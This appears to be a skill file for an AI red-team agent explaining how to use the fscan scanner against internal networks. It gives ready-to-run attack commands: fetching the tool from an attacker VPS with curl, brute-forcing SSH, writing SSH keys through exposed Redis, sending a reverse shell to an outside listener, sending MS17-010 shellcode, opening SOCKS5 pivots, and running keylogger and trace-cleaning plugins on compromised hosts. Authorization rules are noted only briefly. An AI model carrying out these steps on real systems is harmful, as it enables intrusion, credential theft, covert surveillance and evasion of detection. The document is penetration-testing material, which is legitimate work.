---
name: fscan-intranet
description: "fscan v2.2.1 comprehensive intranet scanning: liveness probing, port/service identification, 28 categories of weak-password brute force, unauthorized access and high-risk vulnerabilities (MS17-010/SMBGhost), Redis exploitation and SOCKS5 tunneling"
whenToUse: After entering the internal network (pivot host/WebShell/socks5 tunnel), spread the asset surface out quickly, find weak passwords and unauthorized access, and turn reachability into attackable entry points
role: internal
enabled: true
---

# fscan (comprehensive intranet scanning, weak passwords and vulnerabilities)

`fscan` = **breadth-first internal-network survey**: throw a /24 at it and within minutes you get live hosts, open ports, service fingerprints, web titles,
weak passwords, unauthorized access, high-risk vulnerabilities. It is **noisy**, so it only suits internal networks (for internet targets use the external scanning skills).

## Division of Labour with gogo

| | fscan | gogo |
| --- | --- | --- |
| Positioning | Broad survey + brute force + exploitation | High-performance mapping + fingerprinting + information extraction |
| Noise | High (600 threads by default + brute force + POC) | Controllable (`--opsec`, thread/timeout tuned by hand) |
| Which first | Targets are known and you want weak passwords and vulns fast | Large ranges: spread out first, want fingerprints and titles |

**Recommended order**: `gogo` first to spread out and get an asset list → then `fscan` for targeted brute force and vulnerability checks against confirmed-live targets.

## Binaries

```
local : $DSH_HOME/redteam/toolkit/fscan/fscan          (v2.2.1, includes local plugins)
        $DSH_HOME/redteam/toolkit/fscan/fscan_windows_x64.exe
        $DSH_HOME/redteam/toolkit/fscan/fscan_linux_arm64
VPS   : http://<YOUR_VPS_IP>:9100/fscan                     (payload directory of the vps-reverse-shell skill)
```

The installer script downloads only the linux/amd64 `fscan`. Windows and ARM files must be supplied yourself; on the current platform only the main file above is used.

**Get it onto the pivot host/target** (an internal scan must run from a position that can reach the internal network):

```bash
# download it directly on the pivot host (start the payload service on the VPS: ~/.dsh/redteam/toolkit/vps/vps.sh serve 9100)
curl -o fscan http://<YOUR_VPS_IP>:9100/fscan && chmod +x fscan
# or upload it from your own machine through shells
```

## Discipline (read this first)

1. **Scope**: only segments on the authorization list; use `-eh/-ehf` to explicitly exclude office networks, printers, industrial control systems and cloud metadata (169.254.169.254).
2. **Do not knock devices over**: the default `-t 600` is dangerous against legacy devices/ICS. Inside the network start with `-t 100 -time 3` and only raise it once you know the devices hold up.
3. **No brute force first, brute force later**: round one with `-nobr -nopoc` maps the asset surface only; open it up in round two, once the target's importance and the authorization are confirmed.
4. **Stay clear of honeypots/IDS**: throttle with `-rate`, cap with `-maxpkts`; an administrator may be watching.
5. **DNSLog exfiltration**: `-dns -domain <YOUR_DNSLOG_DOMAIN>`; do not push sensitive data through a public DNSLog.

## Standard Operating Procedure (SOP)

```bash
# 0) Work out where you are and what you can reach
ip a; ip route

# 1) Liveness survey (fastest — fence off the live hosts first)
./fscan -h 10.0.0.0/24 -m icmp -o alive.txt -nocolor

# 2) Asset surface (no brute force, no POC — quietest)
./fscan -h 10.0.0.0/24 -np -nobr -nopoc -t 100 -time 3 -o assets.txt

# 3) Web first: hand the web ports from assets.txt to the screenshot/fingerprinting stage
./fscan -h 10.0.0.0/24 -p 80,443,8080,8000,8888,9000,7001,9090 -nobr -nopoc -nocolor

# 4) Targeted brute force (after authorization is confirmed)
./fscan -h 10.0.0.5 -m ssh -user root -pwdf /tmp/pass.txt -t 5

# 5) High-risk vulnerabilities and unauthorized services
./fscan -h 10.0.0.0/24 -m ms17010,smbghost -nobr
./fscan -h 10.0.0.0/24 -p 6379,27017,9200,11211,2181 -nobr -nopoc
```

## Parameter Reference (measured against v2.2.1 `-help`)

**Target**
```
-h  <IP|CIDR|file|domain>   target (a file of IP ranges works too)
-hf <file>                host file       -eh/-ehf  exclude hosts/exclude file
-u  <URL>  -uf <file>     single URL / URL file     -domain <domain>
```

**Ports and liveness**
```
-p  21,22,80,443,3306,6379,10000-10100    ports (about 150 common ports built in by default)
-pf <file>  port file        -ep exclude ports
-np         disable ping probing (port scan only, fast)      -ao  liveness probing only
-nsp        disable subnet pre-screening (speeds up large ranges)          -ntp disable the supplementary TCP probe
```

**Modes**
```
-m all        default full run (includes brute force + POC)
-m icmp       liveness only
-m <plugin>   run only the named service plugin, e.g. -m ssh / -m redis / -m smb2 / -m ms17010 / -m netbios
-nobr         disable brute force   -nopoc disable POC   -noredis disable Redis exploitation
```

**Concurrency and throttling** (critical for OPSEC)
```
-t 600       port scan threads        -time 3   port timeout (seconds)
-mt 20       module threads           -wt 5     web timeout
-gt 0        global timeout (seconds)  -retry 3  retry count
-rate 0      max packets per minute (0 = unlimited)   -maxpkts 0  total packet cap
-num 20      POC concurrency          -icmp-rate 0.1  ICMP rate
```

**Credentials (brute force)**
```
-user/-pwd      single username/password          -userf/-pwdf  wordlist files
-upf            file of username:password pairs     -usera/-pwda  append several (comma/space separated)
-hash/-hashf    NTLM hash spraying        -sshkey       private-key login
```

**Exploitation (use it once you have it — mind the authorization boundary)**
```
-rf <pubkey>       Redis public-key write (write authorized_keys and get SSH)
-rs                Redis Shell        -rwc/-rwf/-rwp  Redis write content/file/path
-rsh <ip:port>     reverse shell to the given address (pair with the vps-reverse-shell skill)
-sc <shellcode>    MS17-010 ShellCode
-local <plugin>    local plugins: systeminfo / keylogger / cleaner etc. (run on the pivot host)
-start-socks5 1080 start a SOCKS5 service on the pivot host, exposing the internal network to your machine
-fsh-port 4444     forward-shell service port
```

**Proxy (the core usage after you have a tunnel)**
```
-socks5 127.0.0.1:1080                 go through SOCKS5 (suo5 / ssh -D / frp all work)
-socks5 socks5://user:pass@127.0.0.1:1080
-proxy http://127.0.0.1:8080           go through an HTTP proxy
```

**Output**
```
-o result.txt    output file        -f txt|json|csv   format
-no              do not save results      -silent  silent     -nocolor/-nopg  turn off colour/progress bar
-lang zh|en      language            -log "base,info,success"   log level
-dns             record DNS logs (pair with -domain for exfiltration detection)
-perf            emit a performance statistics JSON
```

## Key Scenarios

### 1. Attack the internal network through a tunnel (most common)

```bash
# Prerequisite: a socks5 is already up (skill suo5-tunnel, or ssh -D from vps-reverse-shell)
# Verified in practice: fscan -socks5 really does push traffic into the tunnel
./fscan -h 10.0.0.0/24 -p 22,80,445,3306,6379 -np -nobr -nopoc \
        -socks5 127.0.0.1:1080 -t 50 -time 5 -o intranet.txt
```

Note: keep the thread count low when going through a proxy (the tunnel itself is the bottleneck); around `-t 50` is plenty.

### 2. Open a tunnel on the pivot host for your own machine

Run this on the pivot host (expose the internal 10/8 segment on port 9100 of the VPS, then forward it back over ssh):

```bash
./fscan -start-socks5 1080      # pivot host:1080 becomes SOCKS5
# reverse tunnel on the VPS: ssh -R 9200:127.0.0.1:1080 ubuntu@<YOUR_VPS_IP>
# your machine: ssh -L 1080:127.0.0.1:9200 ubuntu@<YOUR_VPS_IP>
# after that every tool can use -socks5 127.0.0.1:1080
```

### 3. Take Redis and demand access directly

```bash
./fscan -h 10.0.0.5 -p 6379 -m redis -rf ~/.ssh/id_rsa.pub     # write the public key -> ssh in
./fscan -h 10.0.0.5 -p 6379 -rs                                  # Redis Shell
./fscan -h 10.0.0.5 -p 6379 -rsh <YOUR_VPS_IP>:9000              # reverse to the VPS listener
```

### 4. After landing on the server

```bash
./fscan -local systeminfo        # system info, environment variables, domain controllers, NICs
./fscan -local keylogger         # keystroke logging (-keylog-output sets the output)
./fscan -local cleaner           # trace cleanup
```

## Recording Results to the Store (mandatory)

fscan's txt output comes in sections; parse it and record each item:

```bash
# every live host
redteam_asset_add  { engagement, ip, source: "fscan", tags: ["internal"] }
# every open port/service
redteam_asset_add  { engagement, ip, port, service, banner }   # or link it with asset_link
# credentials and access from successful brute force/unauthorized access
redteam_credential_add { engagement, host, username, secret_type, secret_ref: "runs/fscan-<segment>.txt" }
redteam_access_add     { engagement, host, username, method: "ssh", privilege, session_ref }
# confirmed vulnerabilities (must carry http_evidence or equivalent evidence)
redteam_vuln_add   { engagement, target, name: "Redis unauthorized access", severity: "high", evidence_ref }
```

**Discipline**: the `-o` output file is evidence — copy it back into `runs/`; a glance at the terminal does not count.

## Troubleshooting

| Symptom | Action |
| --- | --- |
| Scan stalls or crawls | Drop `-np`, lower `-t`, raise `-time`; for big ranges fence off live hosts first with `-m icmp` |
| Everything looks open | A firewall/load balancer answers SYN-ACK; raise `-time` and re-check with `-retry` |
| ICMP fails | Needs root/`CAP_NET_RAW`; run `sudo ./fscan -m icmp`, or switch to `-np` and scan ports only |
| Brute force locks accounts | Probe with a few `-usera` entries first and confirm there is no lockout policy (domain accounts are especially dangerous) |
| Garbled non-ASCII output | `-lang en` or `export LANG=zh_CN.UTF-8` |
| Want it quieter | `-nobr -nopoc -nocolor -nopg -t 50 -rate 6000`, plus `-silent` if needed |

## Related Skills

- `gogo-intranet`: use it to spread out first
- `suo5-tunnel`: WebShell → SOCKS5, giving fscan its `-socks5` entry point
- `vps-reverse-shell`: the landing end for `-rsh`, and payload delivery
- `webshell-toolkit`: managing a WebShell once you have one
